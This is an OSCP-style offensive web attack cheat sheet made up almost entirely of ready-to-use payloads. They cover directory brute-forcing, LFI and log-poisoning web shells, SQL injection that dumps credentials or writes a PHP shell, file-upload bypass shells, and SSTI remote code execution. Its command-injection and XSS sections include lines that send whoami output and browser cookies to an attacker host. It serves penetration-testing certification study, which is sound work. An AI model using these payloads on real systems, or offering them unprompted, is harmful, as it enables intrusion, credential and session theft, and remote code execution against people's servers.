# Web Attack Techniques — OSCP Cheat Sheet

> Quick-reference offensive web attack guide. Every technique below is relevant to the OSCP exam.

---

## 1. Directory & File Discovery

```bash
# Gobuster — directory brute forcing
gobuster dir -u http://target -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak -t 50

# Feroxbuster — recursive discovery (preferred over gobuster for depth)
feroxbuster -u http://target -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt -d 3

# Wfuzz — parameter fuzzing
wfuzz -c -z file,/usr/share/seclists/Discovery/Web-Content/common.txt --hc 404 http://target/FUZZ
```

---

## 2. LFI/RFI Cheat Sheet

```bash
# --- LFI Payloads ---
# Basic traversal
../../../../etc/passwd
....//....//....//....//etc/passwd        # bypass basic ../ filter
..%2f..%2f..%2f..%2fetc/passwd            # URL-encoded slash
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd    # Full URL encoding

# PHP Wrappers
php://filter/convert.base64-encode/resource=index.php
php://input                                # POST body as code (needs allow_url_include)
data://text/plain,<?php system('id'); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
expect://id                                # needs expect extension

# Interesting files to read
/etc/passwd
/etc/shadow                                # if running as root
/home/<user>/.ssh/id_rsa                   # SSH private keys
/var/log/apache2/access.log                # for log poisoning
/var/log/auth.log                          # auth log poisoning
/proc/self/environ                         # environment variables (may contain secrets)
/proc/self/cmdline                         # running command
/var/www/html/config.php                   # application config

# --- Log Poisoning ---
# 1. Inject into User-Agent
curl -A '<?php system($_GET["c"]); ?>' http://target/

# 2. Include the log
curl "http://target/vuln.php?file=/var/log/apache2/access.log&c=id"
```

---

## 3. SQL Injection Cheat Sheet

```sql
-- Authentication Bypass
admin' OR '1'='1'-- -
admin'--
' OR 1=1-- -
' OR 1=1#

-- Column count enumeration
' ORDER BY 1-- -
' ORDER BY 5-- -          -- increase until error
' UNION SELECT NULL,NULL,NULL-- -  -- match column count

-- Data extraction (MySQL)
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT username,password FROM users-- -
' UNION SELECT NULL,CONCAT(username,':',password) FROM users-- -

-- Database version
' UNION SELECT @@version,NULL-- -             -- MySQL
' UNION SELECT version(),NULL-- -             -- PostgreSQL
' UNION SELECT sqlite_version(),NULL-- -      -- SQLite

-- Read files (MySQL FILE privilege)
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL-- -

-- Write web shell (MySQL FILE + write to web root)
' UNION SELECT '<?php system($_GET["cmd"]); ?>',NULL INTO OUTFILE '/var/www/html/cmd.php'-- -

-- Blind Boolean (MySQL)
' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a'-- -

-- Blind Time (MySQL)
' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)-- -
```

### SQLMap Quick Reference

```bash
# Basic scan
sqlmap -u "http://target/page?id=1" --batch

# With cookie/session
sqlmap -u "http://target/page?id=1" --cookie="PHPSESSID=abc123" --batch

# POST parameter
sqlmap -u "http://target/login" --data="user=admin&pass=test" -p pass --batch

# Enumerate databases, tables, dump
sqlmap -u "http://target/page?id=1" --dbs
sqlmap -u "http://target/page?id=1" -D dbname --tables
sqlmap -u "http://target/page?id=1" -D dbname -T users --dump

# OS shell (if FILE and SUPER privileges)
sqlmap -u "http://target/page?id=1" --os-shell
```

---

## 4. File Upload Bypass

```bash
# Extension bypasses
.php, .phtml, .php3, .php4, .php5, .php7, .phps, .pht, .phar
.PhP, .PHP, .pHP               # Case variations
.php.jpg, .php.png              # Double extension
.php%00.jpg                     # Null byte (legacy)
.php\x00.jpg                    # Null byte (binary)

# Content-Type bypass
Content-Type: image/jpeg        # for a .php file

# Magic bytes bypass
# GIF header + PHP
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif.php

# PNG header + PHP
printf '\x89PNG\r\n\x1a\n<?php system($_GET["cmd"]); ?>' > shell.png.php

# After upload: find and access
curl "http://target/uploads/shell.php?cmd=id"
curl "http://target/uploads/shell.gif.php?cmd=id"
```

---

## 5. Command Injection

```bash
# Operators
; command                # Sequential
| command                # Pipe
|| command               # OR (exec if first fails)
&& command               # AND (exec if first succeeds)
$(command)               # Substitution
`command`                # Backtick substitution
%0acommand               # Newline

# Blind injection → callback
; curl http://ATTACKER_IP/$(whoami)
; wget http://ATTACKER_IP/$(id|base64)
; nslookup $(whoami).ATTACKER_DOMAIN

# Blind injection → time-based
; sleep 5
; ping -c 5 127.0.0.1

# Filter bypasses
c'a't /etc/passwd        # Quote injection
c\at /etc/passwd         # Backslash
cat${IFS}/etc/passwd     # $IFS = Internal Field Separator (space)
{cat,/etc/passwd}        # Brace expansion
```

---

## 6. XSS Payloads

```html
<!-- Basic -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>

<!-- Cookie stealing -->
<script>new Image().src="http://ATTACKER/steal?c="+document.cookie</script>

<!-- Bypasses -->
<ScRiPt>alert(1)</ScRiPt>                         <!-- case variation -->
<img src=x onerror="&#97;lert(1)">                <!-- HTML entity -->
<script>eval(atob('YWxlcnQoMSk='))</script>       <!-- base64 -->
<details open ontoggle=alert(1)>                   <!-- event handler -->
```

---

## 7. SSTI Detection & Exploitation

```
# Detection probes (try each one)
{{7*7}}         → 49 = Jinja2 / Twig
${7*7}          → 49 = FreeMarker / Mako
<%= 7*7 %>      → 49 = ERB
#{7*7}          → 49 = Java EL
${{7*7}}        → 49 = Pebble

# Jinja2 RCE
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# Twig RCE
{{['id']|filter('system')}}

# FreeMarker RCE
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id")}
```

---

## 8. Enumeration Checklist for Web Apps

- [ ] Check robots.txt, sitemap.xml
- [ ] Run directory brute force (gobuster/feroxbuster)
- [ ] Check for common files: `.git/`, `.env`, `backup.zip`, `config.php.bak`
- [ ] View page source — look for comments, hidden fields, JS files
- [ ] Check all cookies — HttpOnly? Secure? Values decodable?
- [ ] Identify technology stack: Wappalyzer, response headers, error messages
- [ ] Test all input fields for injection (SQLi, XSS, CMDi, LFI)
- [ ] Check for default credentials on admin panels
- [ ] Test file upload functionality for bypass
- [ ] Check API endpoints (Burp Suite history)
- [ ] Test for IDOR (change user IDs in requests)
- [ ] Test password reset / forgot password flows

---

**← Back to [05-application-security/README.md](../README.md)**
